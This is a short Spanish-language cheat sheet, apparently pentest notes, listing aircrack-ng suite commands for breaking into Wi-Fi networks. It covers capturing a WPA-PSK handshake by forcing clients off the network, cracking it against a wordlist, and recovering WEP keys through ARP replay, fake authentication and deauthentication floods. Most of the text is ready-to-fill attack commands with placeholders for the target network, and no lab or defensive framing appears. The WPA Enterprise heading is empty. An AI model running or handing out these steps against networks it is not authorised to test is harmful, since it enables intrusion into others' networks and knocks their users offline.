## Proceso estándar **WPA PSK**- Captura de tráfico, crackeo y deautenticación

**OBS:** Comprobar si la tarjeta de red de la antena soporta modo monitor: Si aparece listada en ifconfig pero no en airmon-ng, NO soporta modo monitor.

1. Iniciar la interfaz en modo monitor. Esto creará una nueva interfaz (mon0 o wlan0mon)
```
airmon-ng start wlan0
```
2. Comenzar a capturar el tráfico a través de esta interfaz
```
airodump-ng mon0
```
3. Detectar el bSSID del router la red que se desea atacar. Detener airodump y lanzarlo monitorizando únicamente la red y el canal específico deseado.
```
airodump-ng -c [channel] -bssid [bssid] -w [output_file] [monitor interface]
```
4. Esperar a detectar algún dispositivo cliente conectado a la red. Una vez se tenga la MAC de algún cliente conectado, lanzar comandos de deautenticación sobre ellos para capturar un handshake al reautenticarse.
```
aireplay-ng -0 2 -a [router bssid] -c [client bssid] mon0
```
5. Una vez se haya capturado un handshake, se puede proceder a crackearlo. Se puede utilizar cualquier herramienta de cracking para este paso extrayendo el hash del CAP. En este ejemplo se usa aircrack (para usar toda la suite).
```
aircrack-ng -a2 -b [router bssid] -w [wordlist] [CAP_file]
```
Donde -a es el método que aircrack usará para crackear el handshake (-a2 es WPA p.ej.)

## WPA Enterprise:


## Hackeando redes **WEP**
1. Iniciar la interfaz en modo monitor. Esto creará una nueva interfaz (mon0 o wlan0mon)
```
airmon-ng start wlan0
```
2. Comenzar a capturar el tráfico a través de esta interfaz
```
airodump-ng mon0
```
3. Detectar el bSSID del router la red que se desea atacar. Detener airodump y lanzarlo monitorizando únicamente la red y el canal específico deseado.
```
airodump-ng -c [channel] -bssid [bssid] -w [output_file] [monitor interface]
```
4. Para acelerar el proceso, se intenta aumentar el tráfico legítimo haciendo uso de aireplay, y replicando peticiones ARP de un dispositivo al AP.
```
aireplay-ng --arpreplay [monitor_interface] -e [ESSID] -h [client_bssid]
```
**Nota:** Se pueden intercambiar indistintamente -b [BSSID] con -e [ESSID]

5. Hay otras maneras en las que se puede realizar ese incremento de tráfico en la red.
   * Lanzar intentos de autenticación contra el AP
   ```
   aireplay-ng --fakeauth 0 -a [BSSID] [monitor_interface] -h [host_MAC]
   ```
   * Desconectar clientes legítimos del AP
   ```
   aireplay-ng --deauth 0 -e [ESSID] [monitor_interface]
   ```
 6. Una vez se tengan suficientes paquetes ARP interceptados, se pasará a intentar crackear la clave WEP
```
aircrack-ng [CAP_file]
```